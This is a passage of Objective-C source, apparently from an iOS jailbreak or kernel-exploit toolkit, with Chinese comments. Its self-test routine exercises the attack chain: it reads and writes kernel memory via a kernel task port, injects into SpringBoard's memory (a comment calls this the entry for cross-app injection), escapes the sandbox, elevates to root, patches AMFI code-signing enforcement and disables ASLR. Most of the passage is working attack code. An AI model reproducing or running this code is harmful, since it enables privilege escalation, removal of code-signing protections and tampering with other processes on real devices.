    syslog(LOG_NOTICE, "[KP] aslr flag 0x%08x -> 0x%08x (want disabled=%d, %s)",
           before, after, disabled, ok ? "ok" : "FAIL");
    if (!ok) {
        if (error) {
            *error = KPError(KPErrorASLRFailed,
                             KPLine(@"p_flag 未生效: 0x%08x -> 0x%08x", before, after));
        }
        return NO;
    }
    return YES;
}

- (BOOL)toggleASLR {
    if (!ds_is_ready()) {
        return NO;
    }
    toggleaslr();
    return [self refreshASLRState];
}

#pragma mark - 自检

- (void)runSelfTestToPath:(NSString *)path
               completion:(void (^)(BOOL, NSString *))completion {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSMutableArray<NSString *> *log = [NSMutableArray arrayWithCapacity:64];
        BOOL ok = [self performSelfTestInto:log];
        [self flushLog:log toPath:path];

        KPState st = [self state];
        NSString *summary = KPLine(@"base=0x%llx slide=0x%llx tfp0=%d(%@) root=%d amfi=%d sbx=%d",
                                   st.kernelBase, st.kernelSlide,
                                   st.kernelTaskPortReady, self.kernelPortSource ?: @"-",
                                   st.rooted, st.amfiPatched, st.sandboxEscaped);
        if (completion) {
            dispatch_async(dispatch_get_main_queue(), ^{ completion(ok, summary); });
        }
    });
}

- (BOOL)performSelfTestInto:(NSMutableArray<NSString *> *)log {
    BOOL skipSandbox = NO;
    const char *sbxEnv = getenv("AXSBX");
    if (sbxEnv && strcmp(sbxEnv, "0") == 0) {
        skipSandbox = YES;
    }

    KPAppend(log, @"device=%@ os=%@", [[UIDevice currentDevice] model], [[UIDevice currentDevice] systemVersion]);
    KPAppend(log, @"stage=0 pid=%d", getpid());

    NSError *bootError = nil;
    if (![self bootWithError:&bootError]) {
        KPAppend(log, @"boot=FAIL err=%@", bootError.localizedDescription ?: @"?");
        KPAppend(log, @"result=FAIL");
        return NO;
    }

    KPState st = [self state];
    KPAppend(log, @"stage=1 boot=OK ready=%d", st.ready);
    KPAppend(log, @"kernel_base=0x%llx slide=0x%llx t1sz_boot=0x%llx magic=%d",
             st.kernelBase, st.kernelSlide, st.t1szBoot, st.kernelBaseVerified);
    KPAppend(log, @"our_proc=0x%llx our_task=0x%llx ucred=0x%llx label=0x%llx",
             st.ourProc, st.ourTask, st.ourUcred, st.ourLabel);

    // 内核读回证：kernel_base 起 16 字节
    uint8_t hdr[16] = {0};
    [self readKernel:st.kernelBase into:hdr size:sizeof(hdr)];
    NSMutableString *hex = [NSMutableString string];
    for (size_t i = 0; i < sizeof(hdr); i++) {
        [hex appendFormat:@"%02x", hdr[i]];
    }
    KPAppend(log, @"kernel_head=%s", hex.UTF8String);

    // 进程枚举
    NSArray<NSString *> *procs = [self processSnapshot];
    KPAppend(log, @"proc_count=%lu", (unsigned long)procs.count);
    for (NSUInteger i = 0; i < procs.count && i < 6; i++) {
        KPAppend(log, @"proc[%lu]=%@", (unsigned long)i, procs[i]);
    }

    int sbPid = -1;
    for (NSString *row in procs) {
        if ([row hasSuffix:@" SpringBoard"]) {
            sbPid = row.intValue;
            break;
        }
    }
    uint64_t sbTask = 0;
    if (sbPid > 0) {
        uint64_t sbProc = [self procForPID:sbPid];
        sbTask = [self taskForPID:sbPid];
        uint64_t sbVmMap = [self vmMapForPID:sbPid];
        KPAppend(log, @"springboard pid=%d proc=0x%llx task=0x%llx vmmap=0x%llx",
                 sbPid, sbProc, sbTask, sbVmMap);
    } else {
        KPAppend(log, @"springboard=NOT_FOUND");
    }

    // 端到端跨进程映射验证：本进程 mmap 一页并写入特征值，
    // 再经 vmmapremotepage 反射回来逐字节比对
    {
        size_t pg = 0x4000;
        void *buf = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        if (buf == MAP_FAILED) {
            KPAppend(log, @"selfmap=MMAP_FAIL errno=%d", errno);
        } else {
            const char *sig = "AXQ-PROBE-0xDEADBEEF";
            memset(buf, 0, pg);
            memcpy(buf, sig, strlen(sig) + 1);
            uint64_t outSz = 0;
            NSError *err = nil;
            uint64_t mlocal = [self mapRemotePageForPID:getpid()
                                                address:(uint64_t)(uintptr_t)buf
                                                   size:&outSz
                                                  error:&err];
            if (mlocal) {
                int cmp = memcmp((const void *)(uintptr_t)mlocal, buf, strlen(sig) + 1);
                KPAppend(log, @"selfmap=OK local=0x%llx size=0x%llx match=%d",
                         mlocal, outSz, cmp == 0);
                [self unmapRemotePage:mlocal];
            } else {
                KPAppend(log, @"selfmap=FAIL %@", err.localizedDescription ?: @"?");
            }
            munmap(buf, pg);
        }
    }

    KPAppend(log, @"---- task port ----");
    BOOL tfp0Ok = NO;
    NSError *portErr = nil;
    mach_port_t tfp0 = [self kernelTaskPortWithError:&portErr];
    if (tfp0 != MACH_PORT_NULL) {
        uint8_t viaPort[16] = {0};
        size_t got = 0;
        BOOL read = kp_port_read(tfp0, st.kernelBase, viaPort, sizeof(viaPort), &got);
        uint32_t magic = 0;
        memcpy(&magic, viaPort, sizeof(magic));
        BOOL cross = read && memcmp(viaPort, hdr, sizeof(hdr)) == 0;
        tfp0Ok = read && KPMachoMagic(magic);
        KPAppend(log, @"tfp0=OK src=%@ name=0x%x magic=0x%08x crosscheck=%d",
                 self.kernelPortSource ?: @"?", tfp0, magic, cross);

        uint64_t kaddr = 0;
        if ([self allocateKernelMemory:0x4000 outAddress:&kaddr]) {
            uint8_t pat[24] = {0};
            snprintf((char *)pat, sizeof(pat), "AXKALLOC-%llx", kaddr);
            BOOL wrote = [self writeKernel:kaddr from:pat size:sizeof(pat)];
            uint8_t back[24] = {0};
            BOOL reread = kp_port_read(tfp0, kaddr, back, sizeof(back), NULL);
            BOOL match = reread && memcmp(pat, back, sizeof(pat)) == 0;
            KPAppend(log, @"tfp0_kalloc=0x%llx size=0x4000 write=%d read=%d match=%d",
                     kaddr, wrote, reread, match);
            [self deallocateKernelMemory:kaddr size:0x4000];
        } else {
            KPAppend(log, @"tfp0_kalloc=FAIL");
        }
    } else {
        KPAppend(log, @"tfp0=FAIL %@", portErr.localizedDescription ?: @"?");
    }

    // 自身 task port：拿它读自己刚写好的页，验证「任意进程 task port」这条路
    {
        size_t pg = 0x4000;
        void *buf = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        if (buf != MAP_FAILED) {
            const char *sig = "AXQ-TASKPORT-SELF";
            memset(buf, 0, pg);
            memcpy(buf, sig, strlen(sig) + 1);
            NSError *err = nil;
            mach_port_t selfPort = [self taskPortForPID:getpid() error:&err];
            if (selfPort != MACH_PORT_NULL) {
                char back[32] = {0};
                BOOL read = kp_port_read(selfPort, (uint64_t)(uintptr_t)buf, back, strlen(sig) + 1, NULL);
                KPAppend(log, @"self_port=OK read=%d match=%d", read,
                         read && strcmp(back, sig) == 0);
                mach_port_deallocate(mach_task_self(), selfPort);
                [self.mapLock lock];
                [self.taskPorts removeObjectForKey:@(getpid())];
                [self.mapLock unlock];
            } else {
                KPAppend(log, @"self_port=FAIL %@", err.localizedDescription ?: @"?");
            }
            munmap(buf, pg);
        }
    }

    // SpringBoard task port：跨 App 注入的入口；用「在它 vm_map 里分配一页并往返」验证
    BOOL sbPortOk = NO;
    if (sbPid > 0) {
        NSError *err = nil;
        mach_port_t sbPort = [self taskPortForPID:sbPid error:&err];
        if (sbPort != MACH_PORT_NULL) {
            uint64_t addr = 0;
            BOOL allocated = kp_port_allocate(sbPort, 0x4000, &addr);
            BOOL rt = NO;
            if (allocated) {
                const char *sig = "AXQ-SB-PROBE";
                BOOL wrote = kp_port_write(sbPort, addr, sig, strlen(sig) + 1);
                char back[32] = {0};
                BOOL read = kp_port_read(sbPort, addr, back, strlen(sig) + 1, NULL);
                rt = wrote && read && strcmp(back, sig) == 0;
                mach_vm_deallocate(sbPort, (mach_vm_address_t)addr, 0x4000);
            }
            uint32_t sbMagic = kp_port_read_macho_magic(sbPort, 0x100000000ULL);
            sbPortOk = allocated && rt;
            KPAppend(log, @"sb_port=OK malloc=%d roundtrip=%d macho@0x100000000=0x%08x",
                     allocated, rt, sbMagic);
        } else {
            KPAppend(log, @"sb_port=FAIL %@", err.localizedDescription ?: @"?");
        }
    }

    KPAppend(log, @"---- escalation ----");
    BOOL sbxOk = NO;
    if (skipSandbox) {
        KPAppend(log, @"sandbox=SKIPPED (AXSBX=0)");
        sbxOk = YES;
    } else {
        NSError *sbxErr = nil;
        sbxOk = [self escapeSandboxWithError:&sbxErr];
        KPAppend(log, @"sandbox=%@ %@", sbxOk ? @"ESCAPED" : @"FAIL", sbxErr.localizedDescription ?: @"");
    }

    uid_t uidBefore = getuid();
    NSError *rootErr = nil;
    BOOL rootOk = [self elevateToRootWithError:&rootErr];
    KPAppend(log, @"root uid %u -> %u ok=%d %@", (unsigned)uidBefore, (unsigned)getuid(),
             rootOk, rootErr.localizedDescription ?: @"");

    NSError *amfiErr = nil;
    BOOL amfiOk = [self patchAMFIWithError:&amfiErr];
    KPAppend(log, @"amfi=%@ proc_enforce=@0x%llx cs_enforcement_disable=@0x%llx %@",
             amfiOk ? @"PATCHED" : @"FAIL", self.procEnforceOffset, self.csDisableOffset,
             amfiErr.localizedDescription ?: @"");

    // 补丁后的功能性探针：task_for_pid 是否被放开（失败也无害，只是记录内核返回值）
    mach_port_t probePort = MACH_PORT_NULL;
    kern_return_t tfpKr = KPTaskForPID(sbPid, &probePort);
    if (tfpKr == KERN_SUCCESS && probePort != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), probePort);
    }
    KPAppend(log, @"task_for_pid(sb)=0x%x", tfpKr);

    KPAppend(log, @"---- kaslr ----");
    BOOL aslrInitial = [self refreshASLRState];
    NSError *aslrErr1 = nil;
    BOOL setOk = [self setASLRDisabled:YES error:&aslrErr1];
    BOOL aslrNow = [self refreshASLRState];
    NSError *aslrErr2 = nil;
    BOOL restoreOk = [self setASLRDisabled:!aslrInitial error:&aslrErr2];
    BOOL aslrRestored = [self refreshASLRState];
    BOOL aslrOk = setOk && restoreOk && (aslrNow == NO) && (aslrRestored == aslrInitial);
    KPAppend(log, @"aslr initial=%d disable=%d(%d) restore=%d(%d) final=%d ok=%d",
             aslrInitial, aslrNow, setOk, aslrRestored, restoreOk, aslrRestored, aslrOk);

    BOOL allOk = st.ready && st.kernelBaseVerified && sbPid > 0 && tfp0Ok &&
                 sbxOk && rootOk && amfiOk && aslrOk;
    KPAppend(log, @"result=%@ (base=%d procs=%d tfp0=%d sbport=%d sbx=%d root=%d amfi=%d aslr=%d)",
             allOk ? @"PASS" : @"PARTIAL",
             st.kernelBaseVerified, sbPid > 0, tfp0Ok, sbPortOk, sbxOk, rootOk, amfiOk, aslrOk);
    return allOk;
}

- (void)flushLog:(NSArray<NSString *> *)lines toPath:(NSString *)path {
    NSMutableString *out = [NSMutableString string];
    for (NSString *l in lines) {
        [out appendFormat:@"[KP] %@\n", l];
    }
    NSError *writeError = nil;
    [out writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&writeError];
    if (writeError) {
        syslog(LOG_NOTICE, "[KP] log write failed: %s", writeError.localizedDescription.UTF8String ?: "?");
    }
}

@end
